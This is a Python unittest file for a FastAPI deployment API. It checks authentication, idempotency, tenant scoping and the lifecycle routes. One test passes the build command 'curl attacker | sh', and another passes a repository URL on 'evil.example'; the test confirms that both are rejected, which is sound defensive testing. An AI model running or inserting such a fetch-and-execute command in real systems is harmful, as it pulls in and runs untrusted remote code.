import os
import unittest
from unittest.mock import patch
from uuid import uuid4

from fastapi.testclient import TestClient

from app.main import app


class PichoDeploymentApiTests(unittest.TestCase):
    def setUp(self):
        self.environment = patch.dict(
            os.environ,
            {
                "PICHO_BOOTSTRAP_EMAIL": "operator@example.test",
                "PICHO_BOOTSTRAP_PASSWORD": "test-password",
                "PICHO_AUTH_SECRET": "test-only-secret-with-at-least-32-bytes",
            },
        )
        self.environment.start()
        self.rate_limit = patch("app.main.enforce_login_rate_limit")
        self.rate_limit.start()
        self.mfa_check = patch("app.main.mfa_is_enabled", return_value=False)
        self.mfa_check.start()
        self.session_validation = patch("app.auth.validate_session")
        self.session_validation.start()
        self.session_creation = patch(
            "app.main.create_session",
            return_value="00000000-0000-4000-8000-000000000101",
        )
        self.session_creation.start()
        self.client = TestClient(app)
        login = self.client.post(
            "/api/v1/auth/token",
            json={"email": "operator@example.test", "password": "test-password"},
        )
        self.headers = {
            "Authorization": f"Bearer {login.json()['access_token']}",
            "Idempotency-Key": "test-deploy-001",
        }
        self.payload = {
            "name": "demo-site",
            "repository_url": "https://github.com/example/demo-site",
            "branch": "main",
            "runtime": "python",
            "plan": "shared",
        }

    def tearDown(self):
        self.client.close()
        self.rate_limit.stop()
        self.mfa_check.stop()
        self.session_validation.stop()
        self.session_creation.stop()
        self.environment.stop()

    @patch("app.main.create_deployment")
    def test_create_deployment_returns_queued_intent_without_provisioning(self, create):
        create.return_value = ({"id": str(uuid4()), "status": "queued"}, True)
        response = self.client.post(
            "/api/v1/deployments", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 202)
        self.assertEqual(response.json()["status"], "queued")
        self.assertFalse(response.json()["provisioning_enabled"])
        self.assertEqual(create.call_args.args[0], "operator@example.test")

    def test_create_requires_authentication(self):
        response = self.client.post("/api/v1/deployments", json=self.payload)
        self.assertEqual(response.status_code, 401)

    def test_create_requires_idempotency_key(self):
        response = self.client.post(
            "/api/v1/deployments",
            json=self.payload,
            headers={"Authorization": self.headers["Authorization"]},
        )
        self.assertEqual(response.status_code, 422)

    @patch("app.main.create_deployment")
    def test_idempotency_conflict_returns_409(self, create):
        create.side_effect = ValueError("idempotency_key_reused_with_different_request")
        response = self.client.post(
            "/api/v1/deployments", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 409)

    def test_unsupported_repository_host_is_rejected(self):
        payload = dict(self.payload, repository_url="https://evil.example/demo/site")
        response = self.client.post(
            "/api/v1/deployments", json=payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 422)

    def test_arbitrary_build_commands_are_rejected(self):
        payload = dict(self.payload, build_command="curl attacker | sh")
        response = self.client.post(
            "/api/v1/deployments", json=payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 422)

    @patch("app.main.get_deployment")
    def test_get_deployment_is_tenant_scoped(self, get):
        get.return_value = None
        response = self.client.get(
            f"/api/v1/deployments/{uuid4()}", headers=self.headers
        )
        self.assertEqual(response.status_code, 404)
        get.assert_called_once_with("operator@example.test", unittest.mock.ANY)

    @patch("app.main.list_deployments")
    def test_list_deployments_is_tenant_scoped(self, listing):
        listing.return_value = []
        response = self.client.get("/api/v1/deployments", headers=self.headers)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json(), [])
        listing.assert_called_once_with("operator@example.test", 50)


    @patch("app.main.update_deployment")
    def test_edit_queued_deployment_is_tenant_scoped(self, update):
        deployment_id = uuid4()
        update.return_value = {"id": str(deployment_id), "status": "queued"}
        response = self.client.patch(
            f"/api/v1/deployments/{deployment_id}", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json()["provisioning_enabled"])
        update.assert_called_once_with("operator@example.test", deployment_id, unittest.mock.ANY, "operator@example.test")

    @patch("app.main.update_deployment", return_value=None)
    def test_edit_hides_deployments_owned_by_another_tenant(self, update):
        response = self.client.patch(
            f"/api/v1/deployments/{uuid4()}", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 404)

    @patch("app.main.update_deployment", side_effect=ValueError("deployment_not_editable"))
    def test_edit_rejects_non_queued_intent(self, update):
        response = self.client.patch(
            f"/api/v1/deployments/{uuid4()}", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 409)

    @patch("app.main.cancel_deployment")
    def test_cancel_queued_deployment_is_tenant_scoped(self, cancel):
        deployment_id = uuid4()
        cancel.return_value = {"id": str(deployment_id), "status": "cancelled"}
        response = self.client.post(
            f"/api/v1/deployments/{deployment_id}/cancel", headers=self.headers
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()["status"], "cancelled")
        self.assertFalse(response.json()["provisioning_enabled"])
        cancel.assert_called_once_with("operator@example.test", deployment_id, "operator@example.test")

    @patch("app.main.cancel_deployment", side_effect=ValueError("deployment_not_cancellable"))
    def test_cancel_rejects_non_queued_intent(self, cancel):
        response = self.client.post(
            f"/api/v1/deployments/{uuid4()}/cancel", headers=self.headers
        )
        self.assertEqual(response.status_code, 409)

    @patch("app.main.retry_deployment")
    def test_retry_failed_deployment_is_tenant_scoped(self, retry):
        deployment_id = uuid4()
        retry.return_value = {"id": str(deployment_id), "status": "queued"}
        response = self.client.post(
            f"/api/v1/deployments/{deployment_id}/retry", headers=self.headers
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()["status"], "queued")
        self.assertFalse(response.json()["provisioning_enabled"])
        retry.assert_called_once_with("operator@example.test", deployment_id, "operator@example.test")

    @patch("app.main.retry_deployment", side_effect=ValueError("deployment_not_retryable"))
    def test_retry_rejects_non_failed_intent(self, retry):
        response = self.client.post(
            f"/api/v1/deployments/{uuid4()}/retry", headers=self.headers
        )
        self.assertEqual(response.status_code, 409)

    @patch("app.main.list_deployment_events")
    def test_deployment_events_are_tenant_scoped(self, events):
        deployment_id = uuid4()
        events.return_value = [{"event_type": "deployment.intent.created"}]
        response = self.client.get(
            f"/api/v1/deployments/{deployment_id}/events", headers=self.headers
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json(), [{"event_type": "deployment.intent.created"}])
        events.assert_called_once_with("operator@example.test", deployment_id)

    def test_lifecycle_routes_require_authentication(self):
        deployment_id = uuid4()
        self.assertEqual(self.client.patch(
            f"/api/v1/deployments/{deployment_id}", json=self.payload
        ).status_code, 401)
        self.assertEqual(self.client.post(
            f"/api/v1/deployments/{deployment_id}/cancel"
        ).status_code, 401)
        self.assertEqual(self.client.post(
            f"/api/v1/deployments/{deployment_id}/retry"
        ).status_code, 401)
        self.assertEqual(self.client.get(
            f"/api/v1/deployments/{deployment_id}/events"
        ).status_code, 401)


if __name__ == "__main__":
    unittest.main()
